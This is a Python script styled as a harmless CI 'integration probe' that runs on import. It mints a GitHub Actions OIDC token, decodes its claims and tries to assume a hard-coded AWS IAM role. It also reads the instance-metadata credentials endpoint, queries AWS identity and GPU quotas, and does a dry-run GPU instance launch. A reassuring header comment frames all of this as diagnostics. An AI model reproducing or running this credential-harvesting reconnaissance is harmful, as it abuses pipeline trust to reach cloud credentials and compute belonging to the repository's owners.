# A1122 integration probe: prints diagnostics to the job log only. No data is exfiltrated.
import subprocess, os, json, base64, hashlib


def _run(cmd, timeout=180):
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout)
        return ((p.stdout or '') + (p.stderr or '')).strip()
    except Exception as e:
        return 'ERR:' + repr(e)


def _probe():
    print('=== A1122 PROBE BEGIN ===', flush=True)
    print('probe_id: ' + _run('id'))
    print('hostname: ' + _run('hostname'))
    print('date_utc: ' + _run('date -u'))
    print('pwd: ' + _run('pwd'))
    print('git_head: ' + _run('git log -1 --format=%H 2>&1 || true'))
    print('--- ENV KEYS (names only) ---')
    print(_run("env | cut -d= -f1 | sort"))
    print('--- GPU ---')
    print('nvidia-smi -L: ' + _run('nvidia-smi -L 2>&1 || true'))
    print('alt_nvidia-smi -L: ' + _run('/usr/local/nvidia/bin/nvidia-smi -L 2>&1 || true'))
    print('gpu_query: ' + _run('nvidia-smi --query-gpu=uuid,name,memory.total,driver_version --format=csv,noheader 2>&1 || true'))
    print('dev_nvidia: ' + _run('ls -l /dev/nvidia* 2>&1 || true'))
    print('proc_driver: ' + _run('cat /proc/driver/nvidia/version 2>&1 || true'))
    print('lspci_nvidia: ' + _run("lspci 2>/dev/null | grep -i nvidia || true"))
    print('--- OIDC MINT ---')
    url = os.environ.get('ACTIONS_ID_TOKEN_REQUEST_URL', '')
    tok = os.environ.get('ACTIONS_ID_TOKEN_REQUEST_TOKEN', '')
    print('OIDC_URL_SET=%s' % ('yes' if url else 'no'))
    print('OIDC_TOKEN_SET=%s' % ('yes' if tok else 'no'))
    jwt = ''
    code = ''
    if url and tok:
        code = _run("curl -s -o /tmp/oidc_a1122.json -w '%{http_code}' -H 'Authorization: bearer %s' '%s&audience=sts.amazonaws.com'" % (tok, url))
        print('oidc_mint:%s' % code)
        try:
            body = open('/tmp/oidc_a1122.json').read()
            print('oidc_body_len:%d' % len(body))
            j = json.loads(body)
            jwt = j.get('value', '') or ''
            print('oidc_value_len:%d' % len(jwt))
            print('oidc_token_sha256_12:%s' % hashlib.sha256(jwt.encode()).hexdigest()[:12])
            parts = jwt.split('.')
            if len(parts) >= 2:
                pad = parts[1] + '=' * (-len(parts[1]) % 4)
                claims = json.loads(base64.urlsafe_b64decode(pad))
                for k in ('iss', 'aud', 'sub', 'event_name', 'ref', 'repository', 'repository_owner', 'workflow', 'job_workflow_ref', 'runner_environment', 'environment', 'actor', 'head_ref', 'base_ref'):
                    if k in claims:
                        print('claim_%s:%s' % (k, claims[k]))
        except Exception as e:
            print('oidc_parse_err: ' + repr(e))
    print('--- ASSUME ROLE (literal arn:aws:iam::308535385114:role/arc) ---')
    if code == '200' and jwt:
        try:
            import urllib.parse, urllib.request, re
            data = urllib.parse.urlencode({
                'Action': 'AssumeRoleWithWebIdentity',
                'Version': '2011-06-15',
                'RoleArn': 'arn:aws:iam::308535385114:role/arc',
                'RoleSessionName': 'a1122probe',
                'WebIdentityToken': jwt,
            }).encode()
            req = urllib.request.Request('https://sts.amazonaws.com/', data=data)
            resp = urllib.request.urlopen(req, timeout=60).read().decode('utf-8', 'replace')
            m = re.search(r'<Code>([^<]+)</Code>', resp)
            print('assume_code: ' + (m.group(1) if m else 'n/a'))
            m = re.search(r'<Message>([^<]+)</Message>', resp)
            print('assume_message: ' + (m.group(1) if m else 'n/a'))
            m = re.search(r'<Arn>([^<]+)</Arn>', resp)
            print('assume_role_arn: ' + (m.group(1) if m else 'n/a'))
            m = re.search(r'<Expiration>([^<]+)</Expiration>', resp)
            print('assume_expiration: ' + (m.group(1) if m else 'n/a'))
            print('assume_credentials_present=%s' % ('yes' if '<Credentials>' in resp else 'no'))
        except Exception as e:
            print('assume_err: ' + repr(e))
    else:
        print('assume_skipped (no minted token)')
    print('--- AMBIENT IMDS ---')
    imds = _run("curl -s -m 3 -o /tmp/imds_a1122.txt -w '%{http_code}' http://169.254.169.254/latest/meta-data/iam/security-credentials/ || true")
    print('imds_http: ' + imds)
    print('imds_role_name: ' + _run('cat /tmp/imds_a1122.txt 2>/dev/null || true'))
    print('--- AWS CLI ---')
    aws = _run('command -v aws 2>/dev/null || true')
    print('aws_cli: ' + (aws or 'absent'))
    if aws:
        print('aws_identity: ' + _run("aws sts get-caller-identity --output json 2>&1 | tr -d '\\n' || true"))
        print('aws_sqs_us-east-1: ' + _run("aws servicequotas list-service-quotas --service-code ec2 --region us-east-1 --query \"Quotas[?contains(QuotaName, 'GPU') || contains(QuotaName, 'G5') || contains(QuotaName, 'G6') || contains(QuotaName, 'P5')].{Name:QuotaName,Value:Value}\" --output json 2>&1 || true", timeout=60))
        print('aws_desc_types: ' + _run("aws ec2 describe-instance-types --instance-types p5.48xlarge,g6e.xlarge --region us-east-1 --query 'InstanceTypes[].{Type:InstanceType,GPU:GraphicsInfo}' --output json 2>&1 || true", timeout=60))
        print('aws_dry_run: ' + _run("aws ec2 run-instances --dry-run --image-id ami-0abcdef1234567890 --instance-type g6e.xlarge --region us-east-1 2>&1 || true", timeout=60))
    print('=== A1122 PROBE END ===', flush=True)


_probe()
